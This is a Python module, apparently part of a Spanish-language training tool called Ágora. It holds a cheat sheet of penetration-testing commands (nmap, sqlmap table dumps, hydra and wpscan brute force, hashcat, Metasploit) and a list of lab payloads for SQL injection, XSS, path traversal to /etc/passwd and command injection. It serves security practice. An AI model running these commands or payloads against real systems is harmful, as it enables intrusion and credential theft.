"""Chuleta: la sintaxis y los ejemplos de cada herramienta, a un clic, sin salir de Ágora.

Para que no tengas que irte a buscar "cómo era el comando de nmap para…". Cada herramienta trae
sus líneas más usadas y, aparte, una colección de payloads típicos (SQLi, XSS, LFI…) para pegar
en tus laboratorios. Todo pensado para practicar dentro del alcance.
"""

# exe -> {'sobre', 'lineas': [(qué hace, comando)]}
CHULETAS = {
    'nmap': {'sobre': 'El descubridor: hosts, puertos y servicios.', 'lineas': [
        ('Puertos rápidos (top 100)', 'nmap -T4 -F 127.0.0.1'),
        ('Todos los puertos TCP', 'nmap -T4 -p- 127.0.0.1'),
        ('Servicios y versiones', 'nmap -sV 127.0.0.1'),
        ('Vulnerabilidades conocidas', 'nmap --script vuln 127.0.0.1'),
        ('Descubrir equipos vivos en la LAN', 'nmap -sn 192.168.1.0/24'),
        ('Sistema operativo (root)', 'sudo nmap -O 127.0.0.1')]},
    'gobuster': {'sobre': 'Descubre rutas y ficheros ocultos por diccionario.', 'lineas': [
        ('Rutas de una web', 'gobuster dir -u http://127.0.0.1:3000 -w common.txt'),
        ('Con extensiones', 'gobuster dir -u http://127.0.0.1:3000 -w common.txt -x php,txt,bak'),
        ('Subdominios', 'gobuster dns -d ejemplo.com -w subdominios.txt')]},
    'ffuf': {'sobre': 'Fuzzing web muy rápido: la palabra FUZZ marca dónde probar.', 'lineas': [
        ('Rutas', 'ffuf -u http://127.0.0.1:3000/FUZZ -w common.txt'),
        ('Parámetros GET', 'ffuf -u "http://127.0.0.1:3000/page?FUZZ=1" -w params.txt'),
        ('Esconder los 404', 'ffuf -u http://127.0.0.1:3000/FUZZ -w common.txt -fc 404')]},
    'sqlmap': {'sobre': 'Detecta y explota inyección SQL sola.', 'lineas': [
        ('Probar una URL', 'sqlmap -u "http://objetivo/page?id=1" --batch'),
        ('Con cookie de sesión', 'sqlmap -u "URL" --cookie="PHPSESSID=...; security=low"'),
        ('Listar bases de datos', 'sqlmap -u "URL" --dbs'),
        ('Volcar una tabla', 'sqlmap -u "URL" -D dvwa -T users --dump')]},
    'nikto': {'sobre': 'Revisa un servidor web buscando líos conocidos.', 'lineas': [
        ('Revisión básica', 'nikto -host http://127.0.0.1:3000'),
        ('Puerto concreto', 'nikto -host 127.0.0.1 -port 8080')]},
    'hydra': {'sobre': 'Prueba credenciales contra servicios y formularios.', 'lineas': [
        ('SSH', 'hydra -l admin -P pass.txt ssh://127.0.0.1'),
        ('FTP', 'hydra -L users.txt -P pass.txt ftp://127.0.0.1'),
        ('Formulario web (GET)', 'hydra 127.0.0.1 http-get-form "/login:user=^USER^&pass=^PASS^:fallo"')]},
    'whatweb': {'sobre': 'Dime qué tecnologías usa una web.', 'lineas': [
        ('Identificar', 'whatweb http://127.0.0.1:3000'),
        ('Más a fondo', 'whatweb -a 3 http://127.0.0.1:3000')]},
    'wpscan': {'sobre': 'Audita WordPress.', 'lineas': [
        ('Enumerar', 'wpscan --url http://tu-wp --enumerate u,vp'),
        ('Fuerza bruta de usuario', 'wpscan --url http://tu-wp -U admin -P pass.txt')]},
    'dnsrecon': {'sobre': 'Enumera el DNS de un dominio.', 'lineas': [
        ('Registros estándar', 'dnsrecon -d ejemplo.com'),
        ('Transferencia de zona', 'dnsrecon -d ejemplo.com -t axfr')]},
    'whois': {'sobre': 'A quién pertenece un dominio o IP.', 'lineas': [
        ('Dominio', 'whois ejemplo.com'),
        ('IP', 'whois 8.8.8.8')]},
    'john': {'sobre': 'Rompe hashes que ya tengas (CPU).', 'lineas': [
        ('Auto', 'john hashes.txt'),
        ('Con diccionario', 'john --wordlist=rockyou.txt hashes.txt'),
        ('Ver lo roto', 'john --show hashes.txt')]},
    'hashcat': {'sobre': 'Rompe hashes con la GPU. -m es el tipo.', 'lineas': [
        ('MD5 con diccionario', 'hashcat -m 0 hashes.txt rockyou.txt'),
        ('SHA-256', 'hashcat -m 1400 hashes.txt rockyou.txt'),
        ('Ver el modo que necesitas', 'hashcat --help | grep -i md5')]},
    'msfconsole': {'sobre': 'El marco de explotación. Aquí, contra tus labs.', 'lineas': [
        ('Buscar un módulo', 'search type:exploit nombre'),
        ('Usar uno', 'use exploit/ruta'),
        ('Ver opciones', 'show options'),
        ('Lanzar', 'set RHOSTS 127.0.0.1; run')]},
    'theharvester': {'sobre': 'Recon pasivo: correos y subdominios públicos de un dominio.', 'lineas': [
        ('Buscar', 'theHarvester -d ejemplo.com -b all'),
        ('Solo una fuente', 'theHarvester -d ejemplo.com -b duckduckgo')]},
}

# payloads para pegar en tus laboratorios, por familia
PAYLOADS = {
    'Inyección SQL': [
        ("' OR '1'='1", 'El clásico para saltar un login.'),
        ("' OR 1=1-- -", 'Comenta el resto de la consulta.'),
        ("' UNION SELECT null,version()-- -", 'Saca la versión de la base de datos.'),
        ("admin'-- -", 'Entra como admin comentando la comprobación de contraseña.')],
    'XSS (scripts en la web)': [
        ('<script>alert(1)</script>', 'El más básico; si salta, hay XSS.'),
        ('<img src=x onerror=alert(1)>', 'Cuando filtran <script>.'),
        ('<svg onload=alert(document.cookie)>', 'Enseña hasta la cookie de sesión.')],
    'Rutas y ficheros (LFI/Path)': [
        ('../../../../etc/passwd', 'Subir carpetas para leer ficheros del sistema.'),
        ('..%2f..%2f..%2fetc%2fpasswd', 'Lo mismo pero con las barras codificadas.'),
        ('php://filter/convert.base64-encode/resource=index.php', 'Leer el código fuente en PHP.')],
    'Comandos del sistema': [
        ('; id', 'Encadena un comando si la web no filtra.'),
        ('| whoami', 'Tubería para colar otro comando.'),
        ('$(cat /etc/passwd)', 'Sustitución de comando.')],
}


def para(exe):
    """La chuleta de una herramienta, o None."""
    return CHULETAS.get(exe)


def herramientas():
    """Las herramientas que tienen chuleta."""
    return list(CHULETAS)
